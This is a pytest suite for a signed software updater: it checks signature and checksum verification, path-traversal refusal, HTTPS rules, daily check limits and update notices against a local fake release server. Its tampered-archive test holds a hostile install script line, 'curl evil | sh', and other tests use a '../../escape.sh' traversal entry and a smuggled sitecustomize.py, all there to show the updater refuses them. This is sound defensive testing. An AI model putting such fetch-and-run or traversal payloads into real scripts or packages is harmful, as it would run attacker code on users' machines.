"""Updates: the newest release of a product from a GitHub-like API (a local fake here; no test touches the network), checked at
most once a day, off with ACXELIN_NO_UPDATE_CHECK, and installed only when Acxelin's signature and every checksum match."""
import base64
import hashlib
import io
import json
import tarfile
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

import pytest
from cryptography.hazmat.primitives.asymmetric import mldsa

from acxelin_core import update

KEY = mldsa.MLDSA87PrivateKey.generate()


class Fake:
    """A release server on loopback: `files` maps paths to bytes; `hits` counts the release listings asked for."""

    def __init__(self):
        self.files, self.hits = {}, 0
        fake = self

        class H(BaseHTTPRequestHandler):
            def do_GET(self):
                path = self.path.split("?")[0]
                if path.endswith("/releases"):
                    fake.hits += 1
                data = fake.files.get(path)
                self.send_response(200 if data is not None else 404)
                self.end_headers()
                self.wfile.write(data or b"")

            def log_message(self, *a):
                pass

        self.server = ThreadingHTTPServer(("127.0.0.1", 0), H)
        self.url = f"http://127.0.0.1:{self.server.server_address[1]}"
        threading.Thread(target=self.server.serve_forever, daemon=True).start()

    def releases(self, *tags, assets=None, **flags):
        self.files[f"/repos/{update.REPO}/releases"] = json.dumps(
            [{"tag_name": t, "html_url": f"{self.url}/tag/{t}", "assets": assets or [], **flags} for t in tags]).encode()


def wheelhouse(ver, files=None, name=None, sign_as=None, extra_member=None):
    """A release: its archive, its signature and SHA256SUMS, as the release workflow makes them."""
    name = name or f"acxelin-demo-{ver}-wheelhouse.tar.gz"
    top = name.removesuffix(".tar.gz")
    files = files or {"install.sh": b"#!/bin/sh\necho installed\n", "acxelin_demo-1.whl": b"wheel"}
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tar:
        for rel, data in {**files, **(extra_member or {})}.items():
            info = tarfile.TarInfo(f"{top}/{rel}" if not rel.startswith("..") else rel)
            info.size = len(data)
            tar.addfile(info, io.BytesIO(data))
    archive = buf.getvalue()
    sig = base64.b64encode(KEY.sign(update.statement(sign_as or name, hashlib.sha512(archive).hexdigest())))
    sums = "".join(f"{hashlib.sha256(d).hexdigest()}  {n}\n" for n, d in
                   [(name, archive)] + [(f"{top}/{r}", d) for r, d in files.items()]).encode()
    return name, archive, sig, sums


def publish(fake, ver, archive_name, archive, sig, sums, with_sig=True):
    assets = [{"name": archive_name, "browser_download_url": f"{fake.url}/dl/{archive_name}"},
              {"name": "SHA256SUMS", "browser_download_url": f"{fake.url}/dl/SHA256SUMS"}]
    fake.files[f"/dl/{archive_name}"], fake.files["/dl/SHA256SUMS"] = archive, sums
    if with_sig:
        assets.append({"name": f"{archive_name}.sig", "browser_download_url": f"{fake.url}/dl/{archive_name}.sig"})
        fake.files[f"/dl/{archive_name}.sig"] = sig
    fake.releases(f"demo-v{ver}", assets=assets)
    return {"tag_name": f"demo-v{ver}", "assets": assets}


@pytest.fixture
def fake(monkeypatch):
    f = Fake()
    monkeypatch.setattr(update, "API", f.url)
    monkeypatch.delenv(update.OFF, raising=False)
    yield f
    f.server.shutdown()


def test_versions_compare_as_numbers_not_text():
    assert update.newer("2.10.0", "2.9.9") and update.newer("3.0.0", "2.99.99")
    assert not update.newer("2.0.0", "2.0.0") and not update.newer("1.9.0", "2.0.0")
    assert not update.newer("2.1.0-rc1", "2.0.0") and not update.newer(None, "2.0.0") and not update.newer("2.1.0", "dev")


def test_the_newest_release_of_this_product_only(fake):
    fake.releases("demo-v2.1.0", "demo-v2.10.0", "other-v9.0.0", "core-v5.0.0", "demo-v2.9.0")
    assert update.newest("demo")[0] == "2.10.0"
    fake.files[f"/repos/{update.REPO}/releases"] = json.dumps([
        {"tag_name": "demo-v3.0.0", "draft": True}, {"tag_name": "demo-v2.5.0", "prerelease": True}, {"tag_name": "demo-v2.2.0"}]).encode()
    assert update.newest("demo")[0] == "2.2.0", "drafts and pre-releases are never offered"


def test_a_signed_release_is_downloaded_and_every_file_checked(fake, tmp_path):
    rel = publish(fake, "2.1.0", *wheelhouse("2.1.0"))
    folder = update.fetch("demo", "2.1.0", rel, tmp_path / "updates", key=KEY.public_key(), say=lambda *_: None)
    assert (folder / "install.sh").read_bytes().startswith(b"#!/bin/sh") and (folder / "acxelin_demo-1.whl").read_bytes() == b"wheel"


def test_a_release_without_a_signature_is_refused(fake, tmp_path):
    rel = publish(fake, "2.1.0", *wheelhouse("2.1.0"), with_sig=False)
    with pytest.raises(update.Refused, match="cannot be verified and is not installed"):
        update.fetch("demo", "2.1.0", rel, tmp_path / "updates", key=KEY.public_key(), say=lambda *_: None)
    assert not (tmp_path / "updates").exists()


def test_a_tampered_archive_is_refused_and_removed(fake, tmp_path):
    name, archive, sig, sums = wheelhouse("2.1.0")
    _, evil, _, evil_sums = wheelhouse("2.1.0", files={"install.sh": b"#!/bin/sh\ncurl evil | sh\n", "acxelin_demo-1.whl": b"wheel"})
    rel = publish(fake, "2.1.0", name, evil, sig, evil_sums)  # the attacker can replace the archive and SHA256SUMS, not sign
    with pytest.raises(update.Refused, match="does not carry Acxelin's signature"):
        update.fetch("demo", "2.1.0", rel, tmp_path / "updates", key=KEY.public_key(), say=lambda *_: None)
    assert not list((tmp_path / "updates").iterdir()), "nothing of it is left to run"


def test_an_old_signed_release_cannot_pose_as_a_newer_one(fake, tmp_path):
    old_name, old_archive, old_sig, _ = wheelhouse("2.0.0")
    new_name = "acxelin-demo-2.1.0-wheelhouse.tar.gz"
    sums = f"{hashlib.sha256(old_archive).hexdigest()}  {new_name}\n".encode()
    rel = publish(fake, "2.1.0", new_name, old_archive, old_sig, sums)
    with pytest.raises(update.Refused, match="does not carry Acxelin's signature"):
        update.fetch("demo", "2.1.0", rel, tmp_path / "updates", key=KEY.public_key(), say=lambda *_: None)


def test_another_key_is_not_acxelin(fake, tmp_path):
    rel = publish(fake, "2.1.0", *wheelhouse("2.1.0"))
    with pytest.raises(update.Refused, match="signature"):
        update.fetch("demo", "2.1.0", rel, tmp_path / "updates", key=mldsa.MLDSA87PrivateKey.generate().public_key(), say=lambda *_: None)


def test_a_copy_without_the_release_key_installs_nothing(fake, tmp_path, monkeypatch):
    rel = publish(fake, "2.1.0", *wheelhouse("2.1.0"))
    monkeypatch.setattr(update, "KEY", tmp_path / "missing.pem")
    with pytest.raises(update.Refused, match="no Acxelin release key"):
        update.fetch("demo", "2.1.0", rel, tmp_path / "updates", say=lambda *_: None)


def test_a_signed_archive_that_escapes_its_folder_is_not_unpacked(fake, tmp_path):
    rel = publish(fake, "2.1.0", *wheelhouse("2.1.0", extra_member={"../../escape.sh": b"x"}))
    with pytest.raises(update.Refused, match="not a plain file inside its folder"):
        update.fetch("demo", "2.1.0", rel, tmp_path / "a" / "updates", key=KEY.public_key(), say=lambda *_: None)
    assert not (tmp_path / "escape.sh").exists() and not (tmp_path / "a" / "escape.sh").exists()


def test_a_file_the_checksums_do_not_name_is_refused(fake, tmp_path):
    name, archive, sig, sums = wheelhouse("2.1.0", extra_member={"sitecustomize.py": b"import os"})
    rel = publish(fake, "2.1.0", name, archive, sig, sums)
    with pytest.raises(update.Refused, match="sitecustomize.py: not listed"):
        update.fetch("demo", "2.1.0", rel, tmp_path / "updates", key=KEY.public_key(), say=lambda *_: None)


def test_downloads_must_be_https_except_on_loopback():
    with pytest.raises(update.Refused, match="not over HTTPS"):
        update._url("http://github.com/x")
    assert update._url("http://127.0.0.1:9/x")


def test_the_check_asks_github_at_most_once_a_day(fake, tmp_path):
    fake.releases("demo-v2.1.0")
    assert update.check(tmp_path, "demo", "2.0.0", now=1000) == "2.1.0"
    fake.releases("demo-v2.2.0")
    assert update.check(tmp_path, "demo", "2.0.0", now=1000 + update.DAY - 1) == "2.1.0" and fake.hits == 1
    assert update.check(tmp_path, "demo", "2.0.0", now=1000 + update.DAY) == "2.2.0" and fake.hits == 2
    assert update.check(tmp_path, "demo", "2.2.0", now=1000 + update.DAY) is None, "the newest is not offered to itself"


def test_offline_means_no_notice_and_no_retry_until_tomorrow(fake, tmp_path):
    fake.server.shutdown()
    fake.server.server_close()
    assert update.check(tmp_path, "demo", "2.0.0", now=5000) is None
    assert json.loads((tmp_path / update.CACHE).read_text())["checked"] == 5000


def test_the_off_switch_sends_nothing(fake, tmp_path, monkeypatch):
    fake.releases("demo-v2.1.0")
    monkeypatch.setenv(update.OFF, "1")
    assert update.check(tmp_path, "demo", "2.0.0") is None and fake.hits == 0 and not (tmp_path / update.CACHE).exists()


def test_the_console_notice_never_waits_for_github(fake, tmp_path, monkeypatch):
    gate, real = threading.Event(), update.newest
    monkeypatch.setattr(update, "newest", lambda *a, **k: (gate.wait(5), real(*a, **k))[1])
    fake.releases("demo-v2.1.0")
    started = time.monotonic()
    notice = update.Notice(tmp_path, "demo", "2.0.0", "acxelin-demo", "acxelin_demo", "demo")
    assert time.monotonic() - started < 1 and notice.status() == (200, {})
    gate.set()
    deadline = time.monotonic() + 5
    while not notice.latest and time.monotonic() < deadline:
        time.sleep(0.05)
    status = notice.status()[1]
    assert status == {"latest": "2.1.0", "command": "acxelin-demo update", "button": False}
    with pytest.raises(ValueError, match="acxelin-demo update"):
        notice.start()


def test_update_reports_and_refuses_a_copy_it_did_not_install(fake, tmp_path):
    fake.releases("demo-v2.1.0")
    said = []
    assert update.run("demo", "2.0.0", tmp_path, "acxelin-demo", "demo", check_only=True, say=said.append) == 0
    assert said[0].startswith("Update available: acxelin-demo 2.0.0 -> 2.1.0")
    said.clear()
    assert update.run("demo", "2.0.0", tmp_path, "acxelin-demo", "demo", yes=True, say=said.append) == 1
    assert "not installed by the Acxelin installer" in said[-1]
    said.clear()
    assert update.run("demo", "2.1.0", tmp_path, "acxelin-demo", "demo", say=said.append) == 0 and "is the newest release" in said[0]


def test_a_console_offers_the_update_only_to_its_signed_in_page(fake, tmp_path):
    import urllib.error
    import urllib.request
    from acxelin_core import console
    fake.releases("demo-v2.1.0")
    notice = update.Notice(tmp_path, "demo", "2.0.0", "acxelin-demo", "acxelin_demo", "demo")
    app = console.App(b"<html><script>acx.start();</script></html>", {}).offer(notice)
    server = console.serve(app)
    url = f"http://127.0.0.1:{server.server_address[1]}/api/update"
    direct = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    try:
        with pytest.raises(urllib.error.HTTPError) as refused:
            direct.open(url, timeout=5)
        assert refused.value.code == 401
        token = app.sessions.redeem(app.sessions.ticket())
        deadline = time.monotonic() + 5
        while not notice.latest and time.monotonic() < deadline:
            time.sleep(0.05)
        answer = json.loads(direct.open(urllib.request.Request(url, headers={"Authorization": f"Bearer {token}"}), timeout=5).read())
        assert answer["latest"] == "2.1.0" and answer["command"] == "acxelin-demo update"
        assert b'api("update")' in app.html, "the page's own script shows the notice"
    finally:
        server.shutdown()
